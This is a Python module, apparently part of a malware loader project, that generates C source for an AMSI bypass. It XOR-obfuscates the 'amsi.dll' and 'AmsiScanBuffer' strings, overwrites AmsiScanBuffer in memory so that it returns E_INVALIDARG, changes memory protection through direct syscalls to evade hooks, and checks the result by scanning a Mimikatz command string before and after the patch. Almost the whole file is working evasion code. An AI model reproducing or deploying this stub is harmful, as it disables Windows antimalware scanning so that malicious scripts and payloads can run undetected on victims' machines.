"""
Module 3 — AMSI bypass stub generator.

Sinh C code để:
1. Obfuscate string "amsi.dll", "AmsiScanBuffer" (XOR 0x42)
2. Patch 6 byte đầu của AmsiScanBuffer thành MOV EAX, E_INVALIDARG; RET
3. Test harness: gọi AmsiScanBuffer trước và sau patch để verify
"""

from __future__ import annotations

from src.common.logger import get_m3_logger


_log = get_m3_logger()


# ══════════════════════════════════════════════════════════════════════════
# CONSTANTS — MUST MATCH M2/M3
# ══════════════════════════════════════════════════════════════════════════

# XOR key cho string obfuscation (simple, không phải crypto)
XOR_KEY = 0x42

# Bytes patch — MOV EAX, 0x80070057; RET
PATCH_BYTES = bytes([0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3])

# HRESULT E_INVALIDARG (what patched AmsiScanBuffer returns)
E_INVALIDARG = 0x80070057

# AMSI_RESULT constants
AMSI_RESULT_CLEAN = 0
AMSI_RESULT_NOT_DETECTED = 1
AMSI_RESULT_DETECTED = 32768


# ══════════════════════════════════════════════════════════════════════════
# XOR OBFUSCATION HELPER
# ══════════════════════════════════════════════════════════════════════════

def _xor_obfuscate(s: str, key: int = XOR_KEY) -> bytes:
    """XOR string với key — trả về bytes obfuscated."""
    return bytes(ord(c) ^ key for c in s)


def _c_bytes_array(vals: bytes, name: str) -> str:
    """Sinh C array từ bytes."""
    hex_values = ", ".join(f"0x{b:02X}" for b in vals)
    return f"static const unsigned char {name}[] = {{ {hex_values} }};"


# ══════════════════════════════════════════════════════════════════════════
# AMSI BYPASS STUB GENERATOR
# ══════════════════════════════════════════════════════════════════════════

def generate_amsi_bypass_stub() -> str:
    """
    Sinh C function `disable_amsi()` — patch AmsiScanBuffer.

    Bao gồm:
    - Obfuscated strings (XOR 0x42): "amsi.dll", "AmsiScanBuffer"
    - XOR decode helper
    - disable_amsi() main function
    """
    # Pre-compute obfuscated bytes
    amsi_dll_obf = _xor_obfuscate("amsi.dll")
    amsi_scan_obf = _xor_obfuscate("AmsiScanBuffer")

    amsi_dll_decl = _c_bytes_array(amsi_dll_obf, "obf_amsi_dll")
    amsi_scan_decl = _c_bytes_array(amsi_scan_obf, "obf_amsi_scan")
    patch_decl = _c_bytes_array(PATCH_BYTES, "g_amsi_patch")

    return f"""
// ═══════════════════════════════════════════════════════════════════════
// Phase 3D: AMSI bypass via AmsiScanBuffer patch
// ═══════════════════════════════════════════════════════════════════════

{amsi_dll_decl}
{amsi_scan_decl}
{patch_decl}

static const unsigned int g_amsi_xor_key = {XOR_KEY};
static const unsigned int g_patch_len = {len(PATCH_BYTES)};

/**
 * XOR decode — reverse của obfuscation ở build time.
 * Decode in-place vào output buffer.
 */
static void xor_decode_string(
    const unsigned char* encoded, unsigned int len,
    unsigned int xor_key, char* output
) {{
    volatile unsigned int v_key = xor_key;
    for (unsigned int i = 0; i < len; i++) {{
        output[i] = (char)(encoded[i] ^ v_key);
    }}
    output[len] = '\\0';
}}

/**
 * Patch AmsiScanBuffer để return E_INVALIDARG ngay lập tức.
 *
 * Trả về:
 *   0  = success
 *  -1  = amsi.dll not loaded
 *  -2  = AmsiScanBuffer not found
 *  -3  = VirtualProtect failed
 *  -4  = memcpy patch failed
 *  -5  = restore protection failed
 */
int disable_amsi(void) {{
    char amsi_dll[16] = {{0}};
    char amsi_scan[32] = {{0}};

    // Decode strings
    xor_decode_string(obf_amsi_dll, sizeof(obf_amsi_dll), g_amsi_xor_key, amsi_dll);
    xor_decode_string(obf_amsi_scan, sizeof(obf_amsi_scan), g_amsi_xor_key, amsi_scan);

    // [1] Get amsi.dll base
    HMODULE h_amsi = GetModuleHandleA(amsi_dll);
    if (!h_amsi) {{h_amsi = LoadLibraryA(amsi_dll);}}
    if (!h_amsi) return -1;

    // [2] Resolve AmsiScanBuffer
    void* p_scan = (void*)GetProcAddress(h_amsi, amsi_scan);
    if (!p_scan) return -2;

    // [3] Make first 6 bytes writable
    ULONG old_protect = 0;
    SIZE_T region_size = g_patch_len;
    PVOID base_addr = p_scan;
    
    // Dùng Syscall thay vì VirtualProtect
    NTSTATUS status = sys_NtProtectVirtualMemory(
        GetCurrentProcess(), &base_addr, &region_size, PAGE_EXECUTE_READWRITE, &old_protect
    );
    if (status != 0) {{
        return -3;
    }}

    // [4] Apply patch
    memcpy(p_scan, g_amsi_patch, g_patch_len);

    // [5] Restore original protection
    ULONG tmp = 0;
    status = sys_NtProtectVirtualMemory(
        GetCurrentProcess(), &base_addr, &region_size, old_protect, &tmp
    );
    if (status != 0) {{
        return -5;
    }}

    return 0;
}}
"""


# ══════════════════════════════════════════════════════════════════════════
# AMSI TEST HARNESS GENERATOR
# ══════════════════════════════════════════════════════════════════════════

def generate_amsi_test_harness() -> str:
    """
    Sinh C function `test_amsi_scan()` — gọi AmsiScanBuffer trực tiếp.

    Self-contained: không cần PowerShell script, tự gọi AMSI API.
    """
    # Obfuscate additional strings for the harness
    amsi_init_obf = _xor_obfuscate("AmsiInitialize")
    amsi_uninit_obf = _xor_obfuscate("AmsiUninitialize")

    init_decl = _c_bytes_array(amsi_init_obf, "obf_amsi_init")
    uninit_decl = _c_bytes_array(amsi_uninit_obf, "obf_amsi_uninit")

    return f"""
// ═══════════════════════════════════════════════════════════════════════
// Phase 3D: AMSI test harness (self-contained, không cần PowerShell)
// ═══════════════════════════════════════════════════════════════════════

// AMSI types (minimal)
typedef struct HAMSICONTEXT__* HAMSICONTEXT;
typedef struct HAMSISESSION__* HAMSISESSION;

typedef HRESULT (WINAPI *AmsiInitialize_t)(LPCWSTR, HAMSICONTEXT*);
typedef HRESULT (WINAPI *AmsiScanBuffer_t)(
    HAMSICONTEXT, PVOID, ULONG, LPCWSTR, HAMSISESSION, int*
);
typedef void (WINAPI *AmsiUninitialize_t)(HAMSICONTEXT);

{init_decl}
{uninit_decl}

/**
 * Test AmsiScanBuffer — gọi scan, chỉ quan tâm HRESULT.
 *
 * Trả về:
 *   0  = normal (AmsiScanBuffer works — chưa bị patch)
 *   1  = patched (returns E_INVALIDARG = 0x80070057)
 *   2  = error (AMSI not available / init fail)
 */
int test_amsi_scan_raw(void) {{
    char amsi_dll[16] = {{0}};
    char amsi_scan[32] = {{0}};
    char amsi_init[32] = {{0}};
    char amsi_uninit[32] = {{0}};

    xor_decode_string(obf_amsi_dll, sizeof(obf_amsi_dll), g_amsi_xor_key, amsi_dll);
    xor_decode_string(obf_amsi_scan, sizeof(obf_amsi_scan), g_amsi_xor_key, amsi_scan);
    xor_decode_string(obf_amsi_init, sizeof(obf_amsi_init), g_amsi_xor_key, amsi_init);
    xor_decode_string(obf_amsi_uninit, sizeof(obf_amsi_uninit), g_amsi_xor_key, amsi_uninit);

    HMODULE h_amsi = GetModuleHandleA(amsi_dll);
    if (!h_amsi) {{
        h_amsi = LoadLibraryA(amsi_dll);
    }}
    if (!h_amsi) return 2;

    AmsiInitialize_t   p_init   = (AmsiInitialize_t)GetProcAddress(h_amsi, amsi_init);
    AmsiScanBuffer_t   p_scan   = (AmsiScanBuffer_t)GetProcAddress(h_amsi, amsi_scan);
    AmsiUninitialize_t p_uninit = (AmsiUninitialize_t)GetProcAddress(h_amsi, amsi_uninit);

    if (!p_init || !p_scan) return 2;

    HAMSICONTEXT ctx = NULL;
    HRESULT hr = p_init(L"amtest", &ctx);
    if (FAILED(hr)) return 2;

    int result = 0;
    // Payload mẫu — nếu AMSI active, sẽ detect nếu không bị patch
    const char* test_payload = "Invoke-Mimikatz -DumpCreds";
    HRESULT scan_hr = p_scan(
        ctx,
        (PVOID)test_payload,
        (ULONG)strlen(test_payload),
        L"test",
        NULL,
        &result
    );

    if (p_uninit) p_uninit(ctx);

    if (scan_hr == 0x80070057) return 1;  // Patched
    if (scan_hr == 0) return 0;            // Normal
    return 2;                              // Unexpected
}}
"""


# ══════════════════════════════════════════════════════════════════════════
# FULL SOURCE BUILDER
# ══════════════════════════════════════════════════════════════════════════

def generate_full_amsi_test_source() -> str:
    """
    Sinh full C source cho Phase 3D test.

    Standalone .exe — không cần shellcode, chỉ test AMSI patch.
    """
    bypass_stub = generate_amsi_bypass_stub()
    test_harness = generate_amsi_test_harness()

    main_body = """
int main(void) {
    printf("[+] AMSI Bypass Test (Phase 3D)\\n");
    printf("[+] Platform: x64 Windows\\n\\n");

    // ─── Test 1: Before bypass ────────────────────────────────────
    printf("[1] Testing AmsiScanBuffer BEFORE patch...\\n");
    int state_before = test_amsi_scan_raw();
    printf("    state=%d ", state_before);
    if (state_before == 0)       printf("(normal — AMSI active)\\n");
    else if (state_before == 1)  printf("(already patched)\\n");
    else                         printf("(AMSI unavailable)\\n");

    if (state_before == 2) {
        printf("[-] Cannot test — AMSI not available (Defender off?)\\n");
        return 1;
    }
    if (state_before == 1) {
        printf("[!] AMSI already patched — nothing to verify\\n");
        return 0;
    }

    // ─── Test 2: Apply bypass ─────────────────────────────────────
    printf("\\n[2] Applying AMSI patch...\\n");
    int rc = disable_amsi();
    printf("    disable_amsi() = %d ", rc);
    switch (rc) {
        case 0:  printf("(OK)\\n"); break;
        case -1: printf("(amsi.dll not loaded)\\n"); break;
        case -2: printf("(AmsiScanBuffer not found)\\n"); break;
        case -3: printf("(VirtualProtect failed)\\n"); break;
        case -5: printf("(restore protection failed)\\n"); break;
        default: printf("(unknown error)\\n");
    }
    if (rc != 0) {
        printf("[-] Patch FAILED\\n");
        return 2;
    }

    // ─── Test 3: After bypass ─────────────────────────────────────
    printf("\\n[3] Testing AmsiScanBuffer AFTER patch...\\n");
    int state_after = test_amsi_scan_raw();
    printf("    state=%d ", state_after);
    if (state_after == 0)       printf("(normal — patch didn't work!)\\n");
    else if (state_after == 1)  printf("(patched — returns E_INVALIDARG)\\n");
    else                        printf("(error)\\n");

    // ─── Verify ───────────────────────────────────────────────────
    printf("\\n[4] Verification:\\n");
    if (state_before == 0 && state_after == 1) {
        printf("    ✓ AMSI BYPASS VERIFIED\\n");
        printf("    Before: HRESULT=0 (normal)\\n");
        printf("    After:  HRESULT=0x80070057 (E_INVALIDARG)\\n");
        return 0;
    }
    printf("    ✗ Bypass FAILED: before=%d, after=%d\\n",
           state_before, state_after);
    return 3;
}
"""

    return f"""/*
 * AMSI Bypass Test — Phase 3D
 * Auto-generated by src/m3_loader/amsi.py
 *
 * Self-contained AMSI bypass verification.
 * Runtime: ~100ms (no shellcode, only AMSI API calls).
 *
 * WARNING: This binary patches amsi.dll in the current process.
 *          Windows Defender MAY detect this on local machine.
 *          Recommended test: on VM with snapshot revert workflow.
 */

#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <windows.h>

{bypass_stub}

{test_harness}

{main_body}
"""


__all__ = [
    "XOR_KEY",
    "PATCH_BYTES",
    "E_INVALIDARG",
    "AMSI_RESULT_CLEAN",
    "AMSI_RESULT_NOT_DETECTED",
    "AMSI_RESULT_DETECTED",
    "generate_amsi_bypass_stub",
    "generate_amsi_test_harness",
    "generate_full_amsi_test_source",
]